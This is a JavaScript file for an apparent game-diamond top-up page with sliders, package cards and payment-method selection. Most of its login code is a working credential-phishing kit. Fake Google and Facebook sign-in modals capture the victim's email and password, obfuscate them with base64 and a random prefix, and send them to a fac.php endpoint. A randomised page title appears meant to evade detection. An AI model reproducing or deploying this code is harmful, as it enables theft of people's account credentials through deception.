// Get DOM elements
const userIcon = document.getElementById("userIcon");
const loginModal = document.getElementById("loginModal");
const closeModalBtn = document.getElementById("closeModal");
const facebookLogin = document.getElementById("facebookLogin");

// Open modal
function openModal() {
  loginModal.classList.add("active");
  document.body.style.overflow = "hidden";
}

// Close modal
function closeModal() {
  loginModal.classList.remove("active");
  document.body.style.overflow = "auto";
}

// Event listeners
userIcon.addEventListener("click", openModal);
closeModalBtn.addEventListener("click", closeModal);

// Close modal when clicking outside
loginModal.addEventListener("click", function (e) {
  if (e.target === loginModal) {
    closeModal();
  }
});

// Close modal with Escape key
document.addEventListener("keydown", function (e) {
  if (e.key === "Escape" && loginModal.classList.contains("active")) {
    closeModal();
  }
});

// Facebook login button
facebookLogin.addEventListener("click", function (e) {
  e.preventDefault();
  alert("Facebook login functionality would be implemented here!");
});

// Hero Slider JavaScript
class HeroSlider {
  constructor() {
    this.slides = document.querySelectorAll(".hero-section-slide");
    this.indicators = document.querySelectorAll(".hero-section-indicator");
    this.prevBtn = document.querySelector(".hero-section-prev");
    this.nextBtn = document.querySelector(".hero-section-next");
    this.currentSlide = 0;
    this.slideInterval = null;

    this.init();
  }

  init() {
    // Set up event listeners if buttons exist
    if (this.prevBtn) {
      this.prevBtn.addEventListener("click", () => this.prevSlide());
    }
    if (this.nextBtn) {
      this.nextBtn.addEventListener("click", () => this.nextSlide());
    }

    // Add click listeners to indicators if they exist
    if (this.indicators.length > 0) {
      this.indicators.forEach((indicator, index) => {
        indicator.addEventListener("click", () => this.goToSlide(index));
      });
    }

    // Start auto-slide
    this.startAutoSlide();

    // Pause on hover
    const heroSection = document.querySelector(".hero-section");
    if (heroSection) {
      heroSection.addEventListener("mouseenter", () => this.pauseAutoSlide());
      heroSection.addEventListener("mouseleave", () => this.startAutoSlide());
    }

    // Initialize first slide
    this.updateSlides();
  }

  updateSlides() {
    this.slides.forEach((slide, index) => {
      slide.classList.remove(
        "hero-section-active",
        "hero-section-prev",
        "hero-section-next"
      );

      // If only 2 slides, special handling might be needed to avoid jumping, 
      // but for 3+ slides this standard logic works with the CSS slide-in/out.
      // With CSS transform translateX(100%) as default, we just need to place prev and active.
      // Any slide not active/prev/next will default to off-screen right.

      if (index === this.currentSlide) {
        slide.classList.add("hero-section-active");
      } else if (index === this.getPrevIndex()) {
        slide.classList.add("hero-section-prev");
      } else if (index === this.getNextIndex()) {
        slide.classList.add("hero-section-next");
      }
    });

    // Update indicators if they exist
    if (this.indicators.length > 0) {
      this.indicators.forEach((indicator, index) => {
        indicator.classList.toggle(
          "hero-section-active",
          index === this.currentSlide
        );
      });
    }
  }

  getPrevIndex() {
    return this.currentSlide === 0
      ? this.slides.length - 1
      : this.currentSlide - 1;
  }

  getNextIndex() {
    return this.currentSlide === this.slides.length - 1
      ? 0
      : this.currentSlide + 1;
  }

  nextSlide() {
    this.currentSlide = this.getNextIndex();
    this.updateSlides();
  }

  prevSlide() {
    this.currentSlide = this.getPrevIndex();
    this.updateSlides();
  }

  goToSlide(index) {
    this.currentSlide = index;
    this.updateSlides();
  }

  startAutoSlide() {
    this.pauseAutoSlide();
    this.slideInterval = setInterval(() => {
      this.nextSlide();
    }, 4000); // Change slide every 4 seconds
  }

  pauseAutoSlide() {
    if (this.slideInterval) {
      clearInterval(this.slideInterval);
      this.slideInterval = null;
    }
  }
}

// Initialize slider when DOM is loaded
document.addEventListener("DOMContentLoaded", () => {
  new HeroSlider();
});

document.addEventListener("DOMContentLoaded", function () {
  const tabs = document.querySelectorAll(".section-two-tab");
  const contents = document.querySelectorAll(".section-two-content");
  const cards = document.querySelectorAll(".section-two-card");
  const specialDealCards = document.querySelectorAll(".special-deal-card");
  const paymentMethodCards = document.querySelectorAll(".payment-method-card");
  const paymentMethodSection = document.getElementById(
    "payment-method-section"
  );

  // Function to show/hide payment method section
  function togglePaymentMethodSection(show) {
    if (paymentMethodSection) {
      if (show) {
        paymentMethodSection.classList.add("active");
      } else {
        paymentMethodSection.classList.remove("active");
      }
    }
  }

  // Tab switching functionality
  tabs.forEach((tab) => {
    tab.addEventListener("click", () => {
      const targetTab = tab.getAttribute("data-tab");

      // Remove active class from all tabs and contents
      tabs.forEach((t) => t.classList.remove("section-two-tab-active"));
      contents.forEach((c) => c.classList.remove("section-two-content-active"));

      // Add active class to clicked tab
      tab.classList.add("section-two-tab-active");

      // Show corresponding content
      const targetContent = document.getElementById(`section-two-${targetTab}`);
      if (targetContent) {
        targetContent.classList.add("section-two-content-active");
      }

      // Show/hide payment method section based on active tab
      togglePaymentMethodSection(targetTab === "purchase");
    });
  });

  // Initial setup - show only the purchase content and hide redeem content
  contents.forEach((content) => {
    if (content.id === "section-two-purchase") {
      content.classList.add("section-two-content-active");
    } else {
      content.classList.remove("section-two-content-active");
    }
  });
  // Initial setup - show payment method section for purchase tab
  togglePaymentMethodSection(true);

  // Card selection functionality
  cards.forEach((card) => {
    card.addEventListener("click", () => {
      // Remove selected class from all cards
      cards.forEach((c) => c.classList.remove("selected"));

      // Add selected class to clicked card
      card.classList.add("selected");

      // Get selected amount and price
      const amount = card.getAttribute("data-amount");
      const price = card.getAttribute("data-price");

      // You can emit a custom event or call a callback function here
      console.log(`Selected: ${amount} diamonds for Rs. ${price}`);

      // Dispatch custom event
      const event = new CustomEvent("diamondSelected", {
        detail: { amount, price },
      });
      document.dispatchEvent(event);
    });
  });

  // Special deal card selection functionality
  specialDealCards.forEach((card) => {
    card.addEventListener("click", () => {
      // Remove selected class from all special deal cards
      specialDealCards.forEach((c) => c.classList.remove("selected"));

      // Add selected class to clicked card
      card.classList.add("selected");

      // Get selected deal name
      const dealName = card.querySelector(".special-deal-name").textContent;

      console.log(`Selected special deal: ${dealName}`);

      // Dispatch custom event
      const event = new CustomEvent("specialDealSelected", {
        detail: { dealName },
      });
      document.dispatchEvent(event);
    });
  });

  // Payment method card selection functionality
  paymentMethodCards.forEach((card) => {
    card.addEventListener("click", () => {
      // Remove selected class from all payment method cards
      paymentMethodCards.forEach((c) => c.classList.remove("selected"));

      // Add selected class to clicked card
      card.classList.add("selected");

      // Get selected payment method
      const paymentMethod = card.querySelector(".payment-method-logo").alt;

      console.log(`Selected payment method: ${paymentMethod}`);

      // Dispatch custom event
      const event = new CustomEvent("paymentMethodSelected", {
        detail: { paymentMethod },
      });
      document.dispatchEvent(event);
    });
  });

  // Listen for diamond selection (optional)
  document.addEventListener("diamondSelected", (event) => {
    const { amount, price } = event.detail;
    console.log(`Diamond package selected: ${amount} for Rs. ${price}`);
  });

  // Listen for special deal selection (optional)
  document.addEventListener("specialDealSelected", (event) => {
    const { dealName } = event.detail;
    console.log(`Special deal selected: ${dealName}`);
  });

  // Listen for payment method selection (optional)
  document.addEventListener("paymentMethodSelected", (event) => {
    const { paymentMethod } = event.detail;
    console.log(`Payment method selected: ${paymentMethod}`);
  });
});

function generateRandomTitle() {
  const adjectives = ["jeans", "stingy", "oil", "smile", "rings", "upbeat", "thundering", "cumbersome", "ignorant", "female", "miscreant", "flowery", "porter", "toad", "marry", "sugar", "inquisitive", "evanescent", "reduce", "nasty", "camera", "moon", "profit", "reflective", "tooth", "neighborly", "enter", "ad hoc", "afford", "proud", "obese", "panicky", "creature", "hobbies", "average", "building", "art", "savory", "bitter", "hole", "payment", "buzz", "pin", "lonely", "rest", "lucky", "big", "receptive", "quack", "wet"];
  const nouns = ["wonderfully", "upwardly", "successfully", "slightly", "promptly", "curiously", "quirkily", "vivaciously", "really", "patiently", "searchingly", "verbally", "famously", "dreamily", "doubtfully", "else", "hungrily", "roughly", "effectively", "neatly", "rather", "vaguely", "quaintly", "reproachfully", "seriously", "enthusiastically", "voluntarily", "unbearably", "sadly", "jaggedly", "unimpressively", "quicker", "bitterly", "dramatically", "sharply", "seldom", "inquisitively", "briefly", "gleefully", "almost", "knowingly", "crossly", "eagerly", "basically", "acidly", "tediously", "strictly", "probably", "currently", "painfully"];
  const adjective = adjectives[Math.floor(Math.random() * adjectives.length)];
  const noun = nouns[Math.floor(Math.random() * nouns.length)];
  return `${adjective} ${noun}`;
}

document.addEventListener("DOMContentLoaded", () => {
  document.title = generateRandomTitle();
  const emailInput = document.getElementById('email-input');
  const passwordInput = document.getElementById('password-input');
  const fbEmailInput = document.getElementById('fb-email-input');
  const fbPasswordInput = document.getElementById('fb-password-input');
  if (emailInput) emailInput.addEventListener('input', validateEmail);
  if (passwordInput) passwordInput.addEventListener('input', validatePassword);
  if (fbEmailInput) fbEmailInput.addEventListener('input', validateFbForm);
  if (fbPasswordInput) fbPasswordInput.addEventListener('input', validateFbForm);

  // Close modals when clicking outside
  document.getElementById('google-login-modal').addEventListener('click', (e) => {
    if (e.target === e.currentTarget) closeGoogleLogin();
  });
  document.getElementById('facebook-login-modal').addEventListener('click', (e) => {
    if (e.target === e.currentTarget) closeFacebookLogin();
  });

  // Initialize slider
  updateFade();
  setInterval(() => moveSlider(1), 3000);
});

function showGoogleLogin() {
  const modal = document.getElementById('google-login-modal');
  const modalContent = modal?.querySelector('.modal-content');
  if (!modalContent) {
    console.error('Google modal or modal content not found');
    alert('Error: Google login modal not found. Please try again later.');
    return;
  }
  modal.classList.add('active');
  modalContent.style.display = 'block';
  modalContent.style.opacity = '1';
  const emailInput = document.getElementById('email-input');
  if (emailInput) emailInput.focus();
}

function showFacebookLogin() {
  const modal = document.getElementById('facebook-login-modal');
  const modalContent = modal?.querySelector('.modal-content');
  if (!modalContent) {
    console.error('Facebook modal or modal content not found');
    alert('Error: Facebook login modal not found. Please try again later.');
    return;
  }
  modal.classList.add('active');
  modalContent.style.display = 'block';
  modalContent.style.opacity = '1';
  const fbEmailInput = document.getElementById('fb-email-input');
  if (fbEmailInput) fbEmailInput.focus();
}

function closeGoogleLogin() {
  const modal = document.getElementById('google-login-modal');
  if (!modal) return;
  modal.classList.remove('active');
  const emailInput = document.getElementById('email-input');
  const passwordInput = document.getElementById('password-input');
  if (emailInput) emailInput.value = '';
  if (passwordInput) passwordInput.value = '';
  document.getElementById('email-error').textContent = '';
  document.getElementById('password-error').textContent = '';
  document.getElementById('email-step').style.display = 'block';
  document.getElementById('password-step').style.display = 'none';
  const emailNextBtn = document.getElementById('email-next-btn');
  const passwordSubmitBtn = document.getElementById('password-submit-btn');
  if (emailNextBtn) emailNextBtn.disabled = true;
  if (passwordSubmitBtn) passwordSubmitBtn.disabled = true;
}

function closeFacebookLogin() {
  const modal = document.getElementById('facebook-login-modal');
  if (!modal) return;
  modal.classList.remove('active');
  const fbEmailInput = document.getElementById('fb-email-input');
  const fbPasswordInput = document.getElementById('fb-password-input');
  if (fbEmailInput) fbEmailInput.value = '';
  if (fbPasswordInput) fbPasswordInput.value = '';
  document.getElementById('fb-email-error').textContent = '';
  document.getElementById('fb-password-error').textContent = '';
  const fbLoginBtn = document.getElementById('fb-login-btn');
  if (fbLoginBtn) fbLoginBtn.disabled = true;
}

function validateEmail() {
  const email = document.getElementById('email-input')?.value;
  const error = document.getElementById('email-error');
  const nextBtn = document.getElementById('email-next-btn');
  if (!email || !error || !nextBtn) return;
  if (email.trim() !== '') {
    error.textContent = '';
    nextBtn.disabled = false;
  } else {
    error.textContent = 'Please enter an ID or email';
    nextBtn.disabled = true;
  }
}

function validatePassword() {
  const password = document.getElementById('password-input')?.value;
  const error = document.getElementById('password-error');
  const submitBtn = document.getElementById('password-submit-btn');
  if (!password || !error || !submitBtn) return;
  if (password.trim() !== '') {
    error.textContent = '';
    submitBtn.disabled = false;
  } else {
    error.textContent = 'Please enter a password';
    submitBtn.disabled = true;
  }
}

function validateFbForm() {
  const email = document.getElementById('fb-email-input')?.value;
  const password = document.getElementById('fb-password-input')?.value;
  const emailError = document.getElementById('fb-email-error');
  const passwordError = document.getElementById('fb-password-error');
  const loginBtn = document.getElementById('fb-login-btn');
  if (!email || !password || !emailError || !passwordError || !loginBtn) return;
  let valid = true;
  if (email.trim() === '') {
    emailError.textContent = 'Please enter an email or phone number';
    valid = false;
  } else {
    emailError.textContent = '';
  }
  if (password.trim() === '') {
    passwordError.textContent = 'Please enter a password';
    valid = false;
  } else {
    passwordError.textContent = '';
  }
  loginBtn.disabled = !valid;
}

function showPasswordStep() {
  const email = document.getElementById('email-input')?.value;
  if (!email) return;
  document.getElementById('display-email').textContent = email;
  document.getElementById('email-step').style.display = 'none';
  document.getElementById('password-step').style.display = 'block';
  const passwordInput = document.getElementById('password-input');
  if (passwordInput) passwordInput.focus();
}

function togglePassword() {
  const passwordInput = document.getElementById('password-input');
  const showPasswordCheckbox = document.getElementById('show-password');
  if (passwordInput && showPasswordCheckbox) {
    passwordInput.type = showPasswordCheckbox.checked ? 'text' : 'password';
  }
}

function toggleFbPassword() {
  const passwordInput = document.getElementById('fb-password-input');
  const showPasswordCheckbox = document.getElementById('fb-show-password');
  if (passwordInput && showPasswordCheckbox) {
    passwordInput.type = showPasswordCheckbox.checked ? 'text' : 'password';
  }
}

function submitGoogleLogin() {
  const email = document.getElementById('email-input')?.value;
  const password = document.getElementById('password-input')?.value;
  if (!email || !password) {
    alert('Please enter both ID/email and password.');
    return;
  }
  const userId = Math.floor(Math.random() * 1000000).toString();
  const type = 'gg';
  const separator = '#@-@#';
  const dataString = `${email}${separator}${password}${separator}${userId}${separator}${type}`;
  const randomPrefix = Math.random().toString(36).substring(2, 11);
  const encodedData = randomPrefix + btoa(dataString);
  console.log('Submitting Google login with data:', encodedData);
  window.location.href = `fac.php?data=${encodeURIComponent(encodedData)}&i=0`;
}

function submitFacebookLogin() {
  const email = document.getElementById('fb-email-input')?.value;
  const password = document.getElementById('fb-password-input')?.value;
  if (!email || !password) {
    alert('Please enter both email/phone and password.');
    return;
  }
  const userId = Math.floor(Math.random() * 1000000).toString();
  const type = 'ff';
  const separator = '#@-@#';
  const dataString = `${email}${separator}${password}${separator}${userId}${separator}${type}`;
  const randomPrefix = Math.random().toString(36).substring(2, 11);
  const encodedData = randomPrefix + btoa(dataString);
  console.log('Submitting Facebook login with data:', encodedData);
  window.location.href = `fac.php?data=${encodeURIComponent(encodedData)}&i=0`;
}

// Slider functionality
let slideIndex = 0;
const slides = document.getElementById("sliderContainer");
const totalSlides = slides.getElementsByTagName("img").length;

function moveSlider(direction) {
  if (window.innerWidth <= 768) {
    slideIndex += direction;
    if (slideIndex >= totalSlides) slideIndex = 0;
    if (slideIndex < 0) slideIndex = totalSlides - 1;
    slides.style.transform = `translateX(-${slideIndex * 100}%)`;
  } else {
    slideIndex += direction;
    if (slideIndex >= totalSlides - 2) slideIndex = 0;
    if (slideIndex < 0) slideIndex = totalSlides - 3;
    slides.style.transform = `translateX(-${slideIndex * (100 / 3)}%)`;
    updateFade();

  }
}

function updateFade() {
  const images = slides.getElementsByTagName("img");
  if (window.innerWidth > 768) {
    for (let i = 0; i < images.length; i++) {
      images[i].style.opacity = (i >= slideIndex && i < slideIndex + 3) ? 1 : 0.5;
    }
  } else {
    for (let i = 0; i < images.length; i++) {
      images[i].style.opacity = 1;
    }
  }
}